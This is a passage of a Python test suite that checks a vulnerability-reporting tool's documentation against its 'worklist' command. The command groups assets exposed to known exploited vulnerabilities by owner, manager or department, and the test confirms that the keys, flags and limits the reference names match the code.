    desc = test_connect._skill_frontmatter()["description"]
    check("the description triggers on the question", '"KEV assets by owner"' in desc, True)

    # The rules live in the reference and nowhere else: a second copy in SKILL.md is what the byte
    # budget is there to stop, and a copy drifts.
    check("SKILL.md carries the route and not the rules",
          [why for why, frag in WORKLIST_RULES if frag in skill], [])
    for name in ("scripts.md", "recipes.md", "reports.md"):
        check("%s sends a reader to the rules" % name, "[worklist.md](worklist.md)" in _flat("references", name), True)
    check("scripts.md documents the verb", "- `worklist` — **one exposure's asset records grouped by who owns them**"
          in _flat("references", "scripts.md"), True)

    # Every key the reference names is one the verb or `report` returns. Taken from real results:
    # a clean list, a short one that needed a repair, each answer with no list, and a drawn page.
    seen = set()

    def keys(v, prefix=""):
        if isinstance(v, dict):
            for k, x in v.items():
                seen.add(prefix + k)
                keys(x, prefix + k + ".")
        elif isinstance(v, list):
            for x in v:
                keys(x, prefix)

    label = {"name": "Team Owner", "field": "Team_Owner_SmartLabel", "table": "asset", "type": "String",
             "purpose": "", "queryable": True}
    recs = small_fleet()
    recs[9]["Owner_Department"] = "Unknown"
    recs[6]["Team_Owner_SmartLabel"] = "Platform"
    world(m, monkeypatch, recs, labels=(label,), hr="none_configured")
    src = tmp_path / "wl.json"
    keys(run(m, capsys, "--exposure", "kev", "--json-out", str(src)))
    printed, _ = page_of(m, capsys, tmp_path, src)
    keys(printed)
    keys(run(m, capsys, "--exposure", "kev", "--count-only", "--out", str(src)[:-5] + ".csv"))
    world(m, monkeypatch, [asset(0, owner="u0", manager="a@example.com"), asset(1, owner="u1", manager="Ann Example")])
    keys(run(m, capsys, "--exposure", "kev", "--by", "manager"))
    keys(run(m, capsys, "--exposure", "kev", "--by", "department"))
    world(m, monkeypatch, overlapping_fleet(owners=60), overlap=5)
    keys(run(m, capsys, "--exposure", "kev", "--by", "owner", "--json-out", str(src)))
    world(m, monkeypatch, tied_fleet(), overlap=5)
    keys(run(m, capsys, "--exposure", "kev", "--by", "owner"))
    api = world(m, monkeypatch, small_fleet())
    api.fail = lambda b: any(c["operator"] == "empty" and c["searchFieldName"] == "Owner_Department"
                             for g in b["query"] for c in g)
    keys(run(m, capsys, "--exposure", "kev"))
    monkeypatch.setattr(m, "ldg_rebuild", lambda: {t: {"unknown": "HTTP 403"} for t in ("asset", "user")})
    world(m, monkeypatch, small_fleet())
    keys(run(m, capsys, "--exposure", "kev"))
    monkeypatch.setattr(m, "ldg_rebuild", lambda: dict(STAMP))
    monkeypatch.setattr(m, "LIST_MAX_RECORDS", 5)
    stale = tmp_path / "old.csv"
    stale.write_text("x", encoding="utf-8")
    keys(run(m, capsys, "--exposure", "kev", "--out", str(stale)))

    named = set(re.findall(r"`((?:[a-z]+[.])?[a-z]+[A-Z][A-Za-z]*|(?:worklist[.])?complete|matched|narrow)(?::[^`]*)?`", ref))
    check("the reference names keys at all", len(named) > 18, True)
    check("every key the reference names is one the verb or `report` returns", sorted(named - seen), [])
    check("...including the HR state it quotes", (m._WORKLIST_HR_NOTES.keys() >= {"none_configured", "unknown"}), True)

    # Every flag it names exists, and the three exposures and three keys are the ones the verb has.
    wl = m.build_parser().parse_args(["worklist", "--exposure", "kev"])
    rp = m.build_parser().parse_args(["report", "--out", "x.pdf"])
    flags = set(re.findall(r"`(?:report )?(--[a-z-]+)", ref))
    check("the reference names flags at all", flags >= {"--exposure", "--by", "--where", "--count-only", "--out",
                                                         "--json-out", "--split-dir", "--detail"}, True)
    check("every flag the reference names exists on `worklist` or `report`",
          sorted(f for f in flags if not hasattr(wl, f[2:].replace("-", "_")) and not hasattr(rp, f[2:].replace("-", "_"))
                 and f != "--missing"), [])
    check("the exposures and keys it lists are the verb's own",
          (sorted(m.WORKLIST_EXPOSURES), sorted(m.WORKLIST_KEYS)), (["critical", "kev", "risk"], ["department", "manager", "owner"]))
    check("the ceiling it quotes is the verb's", ("first 5,000" in ref, ceiling), (True, 5000))
    check("the number of groups printed is the verb's", ("the 40 largest" in ref, m.WORKLIST_ENVELOPE_GROUPS), (True, 40))
